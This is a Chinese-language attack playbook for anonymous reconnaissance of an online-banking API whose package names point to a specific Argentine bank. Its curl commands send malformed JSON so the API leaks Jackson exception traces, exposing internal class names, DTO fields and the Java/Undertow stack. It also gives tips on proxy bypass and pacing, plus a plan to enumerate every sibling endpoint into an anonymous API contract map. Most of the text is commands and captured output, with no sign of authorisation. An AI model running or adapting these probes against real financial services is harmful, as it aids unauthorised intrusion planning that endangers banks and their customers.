# OBE autogestion /mails：Jackson 未捕获异常原文回显（匿名取得 DTO 契约与后端指纹）

## 结论

`POST /obe/api/autogestion/mails`（Java + Jackson + Undertow 网关，注意与 `/obe/modulos/*` 的 .NET BFF 是两套栈）
在 JSON 请求体出现**字段类型不匹配**或**未知字段**时，不做统一错误包装，把 Jackson 反序列化异常原文
以 `HTTP 400` + `Content-Type: text/html` 直接返回给匿名请求者。

一次请求即泄露：

1. 内部包路径与 DTO 类名 —— `ar.com.supervielle.obe.autogestion.modelo.ConsultaMailsRequest`
2. 反序列化组件 —— `com.fasterxml.jackson.databind`（可据此判断非 Fastjson，放弃 @type 链幻想）
3. 容器实现 —— `io.undertow.servlet.spec.ServletInputStreamImpl`（Java/Undertow，不是 IIS/ASP.NET）
4. 该 DTO 的**完整字段表** —— `captcha` / `cuil` / `nombreUsuario`

价值：零成本拿到精确入参契约 + 技术栈指纹，后续构造合法请求、判断字段级校验边界、
在同族 Java 端点上批量枚举 DTO，都不用再猜。

## 前置条件

- 目标为 OBE 形态企业网银：`/obe/` SPA + 同 host 的 `/obe/api/*` 网关 API
- 公网 443 可达；**零账号、零 Cookie、零 Authorization**，只需 `Content-Type: application/json`
- 执行机挂系统代理 / fake-ip 时必须 `curl --noproxy '*'`（python 用 `requests.Session().trust_env=False`），
  否则代理页会造出假 200 / 假 400 —— 本类目标第一大误判源
- 限速 ≥3s；探针用**合成 CUIL / 用户名**（异常在反序列化阶段抛出，不需要真实数据）

## 复现

### 第 1 发：字段类型错 → 包路径 / 类名 / 容器实现

```bash
curl -sk --noproxy '*' -D - -o b1.txt -X POST \
  'https://<OBE_HOST>/obe/api/autogestion/mails' \
  -H 'Content-Type: application/json' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36' \
  --data '{"cuil":"20000000001","nombreUsuario":"probe","captcha":{"a":1}}'
```

实测回显（HTTP 400 / text/html / 320B）：

```
com.fasterxml.jackson.databind.JsonMappingException: Can not deserialize instance of
java.lang.String out of START_OBJECT token at [Source:
io.undertow.servlet.spec.ServletInputStreamImpl@7ef14b85; line: 1, column: 67]
(through reference chain:
ar.com.supervielle.obe.autogestion.modelo.ConsultaMailsRequest["captcha"])
```

（`captcha` 期望是 String，给了 Object；`@7ef14b85` 是对象哈希，每次不同，不是稳定值）

### 第 2 发：未知字段 → DTO 完整字段表

```bash
curl -sk --noproxy '*' -D - -o b2.txt -X POST \
  'https://<OBE_HOST>/obe/api/autogestion/mails' \
  -H 'Content-Type: application/json' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36' \
  --data '{"cuil":"20000000001","nombreUsuario":"probe","g-recaptcha-response":""}'
```

实测回显（HTTP 400 / text/html / 467B）：

```
com.fasterxml.jackson.databind.exc.UnrecognizedPropertyException: Unrecognized field
"g-recaptcha-response"
(class ar.com.supervielle.obe.autogestion.modelo.ConsultaMailsRequest), not marked as
ignorable (3 known properties: "captcha", "cuil", "nombreUsuario")
... reference chain: ...ConsultaMailsRequest["g-recaptcha-response"]
```

顺手证否一个常见猜想：前端表单里的 `g-recaptcha-response` **不是**该接口的字段，
真实契约只有 `captcha` / `cuil` / `nombreUsuario` 三个。

### 第 3 发：业务层对照（必做）

同一路径、字段全合法但 captcha 无效：

```bash
curl -sk --noproxy '*' -X POST 'https://<OBE_HOST>/obe/api/autogestion/mails' \
  -H 'Content-Type: application/json' -A '<Chrome UA>' \
  --data '{"cuil":"20000000001","nombreUsuario":"probe","captcha":""}'
```

应得 `HTTP 400` + `application/json`（约 42B）业务文案：
`Se produjo un error al validar el captcha.`

这一发的作用是把「未捕获的映射异常路径」和「正常业务校验路径」分开，
证明前两条不是业务层故意回显，而是异常处理链缺失。

## 判据

- 状态码 400 + `Content-Type: text/html` + 正文出现 Java 异常类全名 —— 成立
- 正文出现 `known properties: ...` —— DTO 字段表已到手
- 出现 `io.undertow.servlet.spec.*` —— 容器为 Undertow（Java），可与 .NET/IIS 形态区分
- **证伪**：同样畸形 JSON 返回 400 通用文案（无异常类名/包路径）、500 空体，
  或 `application/json` 的统一错误结构 —— 说明已加固，本条不成立

## 失败时的常见原因

1. **走了代理**：拿到代理错误页/假 400。必须 `--noproxy '*'` 或 `trust_env=False`。
2. **Content-Type 不对**：用 `application/x-www-form-urlencoded` 或漏头，请求根本不进 Jackson 转换器。
3. **命中了 WAF/边缘**：先确认基线（正常 body 返回业务文案）通，再发畸形体；
   若基线就不通，问题在可达性而非本条。
4. **换了环境/路径**：`/obe/api/*` 是网关（Java），不是 `/obe/modulos/*`（.NET）；
   把 .NET 那套 payload 拿来打这里只会得到 404/405。

## 横向复用

同族 Java/Jackson+Undertow 网关通常整族端点共用一个
`MappingJackson2HttpMessageConverter` 与同一异常处理链：把上面两发套到
`/obe/api/` 下其它资源路径（含 autogestion 兄弟接口），即可批量枚举 DTO 字段表、
确认哪些接口漏了错误包装，形成一份精确的匿名 API 契约地图。